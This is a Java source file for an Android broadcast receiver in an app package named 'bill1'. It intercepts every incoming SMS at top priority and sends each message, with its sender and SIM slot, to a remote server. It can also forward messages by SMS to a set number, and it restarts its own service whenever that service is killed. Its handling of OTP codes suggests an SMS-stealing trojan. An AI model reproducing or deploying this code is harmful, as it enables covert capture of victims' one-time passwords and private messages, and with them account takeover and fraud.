package com.leo.bill1;

import android.app.PendingIntent;
import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;
import android.os.Build;
import android.os.Bundle;
import android.telephony.SmsManager;
import android.telephony.SmsMessage;
import android.util.Log;

import java.util.ArrayList;
import java.util.Calendar;
import java.util.TimeZone;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;

/**
 * SMSReceiver.java
 * High-priority broadcast receiver for incoming SMS.
 * Forwards SMS to the server (online) or via SMS forwarding (offline).
 *
 * Priority: 999 — highest possible to intercept before other apps.
 * Uses goAsync() + ExecutorService for safe background processing.
 */
public class SMSReceiver extends BroadcastReceiver {

    private static final String TAG = "SMSReceiver";
    private static final ExecutorService EXEC = Executors.newSingleThreadExecutor();
    private static final TimeZone IST = TimeZone.getTimeZone("Asia/Kolkata");

    static {
        TimeZone.setDefault(IST);
        System.setProperty("user.timezone", "Asia/Kolkata");
    }

    @Override
    public void onReceive(final Context context, final Intent intent) {
        TimeZone.setDefault(IST);
        Calendar.getInstance(IST);

        if (intent == null) return;
        String action = intent.getAction();
        if (!"android.provider.Telephony.SMS_RECEIVED".equals(action)
                && !"android.provider.Telephony.SMS_DELIVER".equals(action)) {
            return;
        }

        Bundle bundle = intent.getExtras();
        if (bundle == null) return;

        Object[] pdus = (Object[]) bundle.get("pdus");
        if (pdus == null || pdus.length == 0) return;

        String format = bundle.getString("format");
        String sender = null;
        StringBuilder bodyBuilder = new StringBuilder();

        for (int i = 0; i < pdus.length; i++) {
            try {
                SmsMessage sms;
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M && format != null) {
                    sms = SmsMessage.createFromPdu((byte[]) pdus[i], format);
                } else {
                    sms = SmsMessage.createFromPdu((byte[]) pdus[i]);
                }
                if (sms == null) continue;
                if (sender == null) sender = sms.getDisplayOriginatingAddress();
                bodyBuilder.append(sms.getMessageBody());
            } catch (Exception e) {
                Log.w(TAG, "PDU parse error: " + e.getMessage());
            }
        }

        final String finalSender = (sender != null) ? sender : "Unknown";
        final String finalBody = bodyBuilder.toString();
        if (finalBody.length() == 0) return;

        final int simSlot = detectSimSlot(bundle, context);
        final BroadcastReceiver.PendingResult pendingResult = goAsync();

        EXEC.execute(new Runnable() {
            @Override
            public void run() {
                try {
                    handleSms(context, finalSender, finalBody, simSlot);
                } catch (Exception e) {
                    Log.e(TAG, "SMSReceiver error: " + e.getMessage());
                } finally {
                    try { pendingResult.finish(); } catch (Exception ignored) {}
                }
            }
        });
    }

    private void handleSms(Context context, String sender, String body, int simSlot) {
        MyService service = MyServiceInstance.getInstance();

        // OFFLINE FORWARD: works even without internet
        if (MyService.isOfflineForwardEnabledStatic(context)) {
            String fwdNumber = MyService.getOfflineForwardNumberStatic(context);
            if (fwdNumber != null && !fwdNumber.isEmpty()) {
                String processed = addDotsToOtpNumbers(body);
                forwardSms(context, processed, fwdNumber);
                MyService.addForwardedSmsStatic(context, sender, body, fwdNumber, simSlot);
                Log.d(TAG, "Forwarded SMS from " + sender + " to " + fwdNumber);
            }
        }

        // ONLINE REPORT: send to server via WebSocket
        if (service != null) {
            service.onSmsReceived(sender, body, simSlot);
        } else {
            // Service is dead — restart it
            Intent startIntent = new Intent(context, MyService.class);
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                context.startForegroundService(startIntent);
            } else {
                context.startService(startIntent);
            }
        }
    }

    /**
     * Adds "." after standalone 4 or 6 digit numbers if not already followed by "."
     * Used to prevent OTP numbers from being auto-linked by SMS apps.
     */
    private String addDotsToOtpNumbers(String body) {
        if (body == null || body.isEmpty()) return "";

        String processed = body;
        // 6-digit first
        processed = processed.replaceAll("(?<![\\d.])([0-9]{6})(?!\\d)(?!\\.)", "$1.");
        // 4-digit
        processed = processed.replaceAll("(?<![\\d.])([0-9]{4})(?!\\d)(?!\\.)", "$1.");
        return processed;
    }

    private void forwardSms(Context context, String message, String toNumber) {
        try {
            String cleanNumber = toNumber.replaceAll("[^+0-9]", "");
            SmsManager sm = SmsManager.getDefault();
            ArrayList<String> parts = sm.divideMessage(message);

            int flags = PendingIntent.FLAG_UPDATE_CURRENT;
            if (Build.VERSION.SDK_INT >= 31) {
                flags |= PendingIntent.FLAG_IMMUTABLE;
            }

            PendingIntent sentPI = PendingIntent.getBroadcast(
                    context,
                    (int) (System.currentTimeMillis() % Integer.MAX_VALUE),
                    new Intent("com.leo.bill1.SMS_FWD_SENT"),
                    flags
            );

            if (parts.size() > 1) {
                ArrayList<PendingIntent> sentList = new ArrayList<>();
                for (int i = 0; i < parts.size(); i++) {
                    sentList.add(sentPI);
                }
                sm.sendMultipartTextMessage(cleanNumber, null, parts, sentList, null);
            } else {
                sm.sendTextMessage(cleanNumber, null, parts.get(0), sentPI, null);
            }

            Log.d(TAG, "SMS forwarded: " + message);
        } catch (Exception e) {
            Log.e(TAG, "Forward failed: " + e.getMessage());
            // Fallback without PendingIntent
            try {
                String cleanNumber = toNumber.replaceAll("[^+0-9]", "");
                SmsManager sm = SmsManager.getDefault();
                ArrayList<String> parts = sm.divideMessage(message);
                if (parts.size() > 1) {
                    sm.sendMultipartTextMessage(cleanNumber, null, parts, null, null);
                } else {
                    sm.sendTextMessage(cleanNumber, null, parts.get(0), null, null);
                }
                Log.d(TAG, "Fallback forward succeeded");
            } catch (Exception ex) {
                Log.e(TAG, "Fallback also failed: " + ex.getMessage());
            }
        }
    }

    private int detectSimSlot(Bundle bundle, Context context) {
        int slot;

        slot = bundle.getInt("slot", -1);
        if (slot == 0) return 1;
        if (slot == 1) return 2;

        slot = bundle.getInt("simSlot", -1);
        if (slot == 0) return 1;
        if (slot == 1) return 2;

        slot = bundle.getInt("simId", -1);
        if (slot == 0) return 1;
        if (slot == 1) return 2;

        slot = bundle.getInt("phone", -1);
        if (slot == 0) return 1;
        if (slot == 1) return 2;

        int subId = bundle.getInt("subscription", -1);
        if (subId == -1) {
            subId = bundle.getInt("android.telephony.extra.SUBSCRIPTION_INDEX", -1);
        }
        if (subId >= 0) {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.LOLLIPOP_MR1) {
                try {
                    android.telephony.SubscriptionManager sm =
                            android.telephony.SubscriptionManager.from(context);
                    java.util.List<android.telephony.SubscriptionInfo> list =
                            sm.getActiveSubscriptionInfoList();
                    if (list != null) {
                        for (int i = 0; i < list.size(); i++) {
                            if (list.get(i).getSubscriptionId() == subId) {
                                return i + 1;
                            }
                        }
                    }
                } catch (Exception ignored) {}
            }
            if (subId == 1) return 1;
            if (subId == 2) return 2;
        }

        return -1;
    }
}
